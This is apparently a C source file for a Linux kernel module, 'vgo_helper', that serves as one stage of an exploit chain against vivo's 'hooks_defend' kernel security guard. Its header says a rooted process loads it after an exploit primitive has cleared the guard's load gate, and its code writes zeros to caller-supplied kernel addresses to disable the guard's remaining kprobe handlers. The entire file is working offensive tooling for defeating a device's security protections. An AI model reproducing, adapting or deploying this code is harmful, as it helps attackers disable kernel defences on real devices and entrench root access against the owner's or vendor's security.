// SPDX-License-Identifier: GPL-2.0
/*
 * vgo_helper — QEMU/product helper for vivo hooks_defend neutralisation.
 *
 * After the exploit primitive has cleared the guard's load gate (the two
 * load_module probe handlers and the module_notify_list link), this small
 * module is loaded by the rooted child.  It zeros the remaining guard-owned
 * kprobe pre_handler fields from kernel space, avoiding one exploit write per
 * open-path probe:
 *
 *   targets=0x...,0x...   comma-separated 8-byte-aligned kernel addresses
 *
 * Every address is written once, read back, and the module init fails with
 * -EIO if any target did not read zero; the caller then falls back to the
 * exploit write primitive for whatever remains.  The module is built per KMI
 * and carries no hooks_defend offsets -- the addresses come from the BTF/BPF
 * discovery in hooks_defend.c.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>
#include <linux/string.h>

#define VGO_MAX_TARGETS 32

static char *targets;
module_param(targets, charp, 0400);
MODULE_PARM_DESC(targets, "Comma-separated kernel addresses to zero (hex)");

static int vgo_parse_hex(const char *s, const char **end, u64 *out)
{
    u64 v = 0;
    unsigned int digits = 0;

    while (*s == ' ' || *s == '\t')
        s++;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X'))
        s += 2;
    for (;;) {
        const char c = *s;
        unsigned int d;

        if (c >= '0' && c <= '9')
            d = (unsigned int)(c - '0');
        else if (c >= 'a' && c <= 'f')
            d = (unsigned int)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F')
            d = (unsigned int)(c - 'A' + 10);
        else
            break;
        v = (v << 4) | (u64)d;
        digits++;
        s++;
    }
    if (!digits)
        return -EINVAL;
    *out = v;
    *end = s;
    return 0;
}

static int vgo_zero_one(u64 addr)
{
    u64 *p;

    if ((addr >> 48) != 0xffffULL || (addr & 7U) != 0U)
        return -EINVAL;
    p = (u64 *)(uintptr_t)addr;
    WRITE_ONCE(*p, 0ULL);
    smp_mb();
    if (READ_ONCE(*p) != 0ULL)
        return -EIO;
    return 0;
}

static int __init vgo_helper_init(void)
{
    const char *p = targets;
    int n = 0;
    int ok = 0;

    if (p == NULL || p[0] == '\0') {
        pr_err("vgo_helper: missing targets= parameter\n");
        return -EINVAL;
    }
    for (;;) {
        const char *end;
        u64 addr;
        int rc;

        while (*p == ' ' || *p == '\t' || *p == ',')
            p++;
        if (*p == '\0')
            break;
        if (n >= VGO_MAX_TARGETS) {
            pr_err("vgo_helper: more than %d targets\n", VGO_MAX_TARGETS);
            return -E2BIG;
        }
        rc = vgo_parse_hex(p, &end, &addr);
        if (rc != 0) {
            pr_err("vgo_helper: bad address near '%.16s'\n", p);
            return rc;
        }
        n++;
        rc = vgo_zero_one(addr);
        if (rc == 0) {
            ok++;
        } else {
            pr_warn("vgo_helper: target %#llx failed rc=%d\n",
                    (unsigned long long)addr, rc);
        }
        p = end;
    }
    if (n == 0) {
        pr_err("vgo_helper: no target addresses parsed\n");
        return -EINVAL;
    }
    pr_info("vgo_helper: zeroed %d/%d target(s)\n", ok, n);
    return ok == n ? 0 : -EIO;
}

static void __exit vgo_helper_exit(void)
{
    pr_info("vgo_helper: unloaded\n");
}

module_init(vgo_helper_init);
module_exit(vgo_helper_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("vivo hooks_defend open-path neutralisation helper");
